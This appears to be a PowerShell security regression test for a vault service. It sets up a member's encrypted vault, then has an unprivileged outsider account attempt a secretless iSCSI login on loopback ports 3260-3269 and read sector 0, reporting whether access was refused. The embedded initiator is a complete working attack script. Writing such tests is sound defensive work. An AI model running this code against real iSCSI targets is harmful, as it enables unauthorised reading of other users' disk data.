# Finding: RT-01
# Accounts: members=1 outsiders=1
# Expect: SAFE
#
# A member turns a vault on; an outsider account (not in rsvault Users) connects a plain TCP socket to the
# service's loopback iSCSI port, logs in without a secret and reads LBA 0. If the login is accepted, the outsider
# reached the decrypted volume with no password and no group membership. Attack runs through RunAs as the outsider; the
# iSCSI initiator is pure .NET sockets (no Win32), so nothing needs elevation to compile.
param([hashtable]$Rig)

$ErrorActionPreference = 'Stop'
Set-StrictMode -Version Latest

$exe = $Rig.Exe
$member = $Rig.Members[0]
$outsider = $Rig.Outsiders[0]
$name = 'rtone'
$mRoot = Join-Path $Rig.WorkRoot 'rt01-member'
$mApp = Join-Path $mRoot 'appdata'
$mHome = Join-Path $mRoot 'home'
$created = $false
$turnedOn = $false

function Member-Env {
    param([string]$Body)
    @"
`$env:APPDATA = '$mApp'
`$env:USERPROFILE = '$mHome'
$Body
"@
}

try {
    New-Item -ItemType Directory -Force -Path $mApp, $mHome | Out-Null

    # Setup as the member: create and turn on a vault (needs the installed service).
    $out = & $Rig.RunAs $member (Member-Env "'dummy-pass' | & '$exe' create $name --size 8M --quick --password-stdin --json")
    if ($out -notmatch '"ok":true') { return "ERROR: member create failed: $out" }
    $created = $true

    $out = & $Rig.RunAs $member (Member-Env "'dummy-pass' | & '$exe' on $name --password-stdin --json")
    if ($out -notmatch '"ok":true') { return "ERROR: member on failed: $out" }
    $turnedOn = $true

    # Attack as the outsider: speak minimal iSCSI to each candidate port and read LBA 0.
    $attack = @'
function New-Bhs { $b = New-Object byte[] 48; return ,$b }
function Set-U32 { param($b,$off,[uint32]$v)
    $b[$off]   = [byte](($v -shr 24) -band 0xff)
    $b[$off+1] = [byte](($v -shr 16) -band 0xff)
    $b[$off+2] = [byte](($v -shr 8)  -band 0xff)
    $b[$off+3] = [byte]($v -band 0xff) }
function Send-Pdu { param($stream,$bhs,[byte[]]$data)
    if ($null -eq $data) { $data = New-Object byte[] 0 }
    $len = $data.Length
    $bhs[5] = [byte](($len -shr 16) -band 0xff)
    $bhs[6] = [byte](($len -shr 8) -band 0xff)
    $bhs[7] = [byte]($len -band 0xff)
    $stream.Write($bhs,0,48)
    if ($len -gt 0) { $stream.Write($data,0,$len) }
    $pad = (4 - ($len % 4)) % 4
    if ($pad -gt 0) { $stream.Write((New-Object byte[] $pad),0,$pad) }
    $stream.Flush() }
function Read-Exact { param($stream,$count)
    $buf = New-Object byte[] $count; $got = 0
    while ($got -lt $count) {
        $n = $stream.Read($buf,$got,$count-$got)
        if ($n -le 0) { throw 'eof' }
        $got += $n }
    return ,$buf }
function Recv-Pdu { param($stream)
    $bhs = Read-Exact $stream 48
    $ahs = [int]$bhs[4] * 4
    $dlen = ([int]$bhs[5] -shl 16) -bor ([int]$bhs[6] -shl 8) -bor [int]$bhs[7]
    $padded = $ahs + [int][math]::Ceiling($dlen/4.0)*4
    $data = $null
    if ($padded -gt 0) { $rest = Read-Exact $stream $padded; $data = $rest[$ahs..($ahs+$dlen-1)] }
    return @{ Bhs = $bhs; Data = $data } }

$name = '__NAME__'
$iqn = "iqn.2026-12.local.rsvault:$name"
$found = ''
$connected = 0
$refused = 0
$errors = @()
foreach ($port in 3260..3269) {
    $client = New-Object System.Net.Sockets.TcpClient
    try { $client.Connect('127.0.0.1', $port) } catch { $client.Close(); continue }   # nothing listens on this port
    $connected++
    try {
        $client.ReceiveTimeout = 5000
        $stream = $client.GetStream()
        $login = New-Bhs
        $login[0] = 0x43              # immediate | LOGIN_REQUEST
        $login[1] = 0x87              # T | CSG=1 | NSG=3
        $login[8] = 0x40; $login[13] = 1
        Set-U32 $login 16 1
        Set-U32 $login 24 1
        $keys = "InitiatorName=iqn.attacker:evil`0SessionType=Normal`0TargetName=$iqn`0"
        Send-Pdu $stream $login ([System.Text.Encoding]::ASCII.GetBytes($keys))
        $resp = Recv-Pdu $stream
        if ($resp.Bhs[36] -ne 0) { $refused++; $client.Close(); continue }   # login refused by this target
        $cmd = New-Bhs
        $cmd[0] = 0x01; $cmd[1] = 0xC0   # SCSI command, final | read
        Set-U32 $cmd 16 2
        Set-U32 $cmd 20 512
        Set-U32 $cmd 24 2
        Set-U32 $cmd 28 1
        $cmd[32] = 0x28; $cmd[40] = 1    # READ(10), 1 block
        Send-Pdu $stream $cmd $null
        $din = Recv-Pdu $stream
        $client.Close()
        # A vault disk is MBR: LBA 0 is the partition table (boot signature 55 AA), not the NTFS boot sector.
        $isData = ($din.Bhs[0] -band 0x3f) -eq 0x25 -and $din.Data -and $din.Data.Length -ge 512
        if ($isData -and (($din.Data[510] -eq 0x55 -and $din.Data[511] -eq 0xAA) -or [System.Text.Encoding]::ASCII.GetString($din.Data[3..6]) -eq 'NTFS')) {
            $found = "SECTOR:$port"; break
        }
        if (-not $found) { $found = "LOGIN:$port" }   # logged in without a secret, read not confirmed
    } catch { $errors += "port ${port}: $($_.Exception.Message)"; try { $client.Close() } catch {} }
}
if ($found) { "FOUND $found" }
elseif ($errors.Count -gt 0) { "ERRORS " + ($errors -join ' | ') }
elseif ($connected -eq 0) { "NOCONNECT" }
elseif ($refused -eq $connected) { "NONE" }
else { "ERRORS $refused of $connected logins refused" }
'@
    $attack = $attack.Replace('__NAME__', $name)
    $result = (& $Rig.RunAs $outsider $attack | Out-String).Trim()

    if ($result -match 'FOUND SECTOR:(\d+)') {
        return "VULNERABLE: outsider (not in rsvault Users) logged in without a secret and read LBA 0 of member vault '$name' over 127.0.0.1:$($Matches[1])"
    } elseif ($result -match 'FOUND LOGIN:(\d+)') {
        return "VULNERABLE: outsider (not in rsvault Users) logged in to member vault '$name' without a secret over 127.0.0.1:$($Matches[1])"
    } elseif ($result -eq 'NONE') {
        return "SAFE: every loopback target refused the outsider's login for '$name'"
    } elseif ($result -eq 'NOCONNECT') {
        return "ERROR: outsider could not connect to any loopback port 3260-3269; the target was not reached"
    } else {
        return "ERROR: outsider initiator inconclusive: $result"
    }
} catch {
    return "ERROR: $($_.Exception.Message)"
} finally {
    if ($turnedOn) { try { & $Rig.RunAs $member (Member-Env "& '$exe' off $name --json") | Out-Null } catch {} }
    if ($created)  { try { & $Rig.RunAs $member (Member-Env "'dummy-pass' | & '$exe' delete $name --yes --password-stdin --json") | Out-Null } catch {} }
    try { Remove-Item -LiteralPath $mRoot -Recurse -Force -ErrorAction SilentlyContinue } catch {}
}
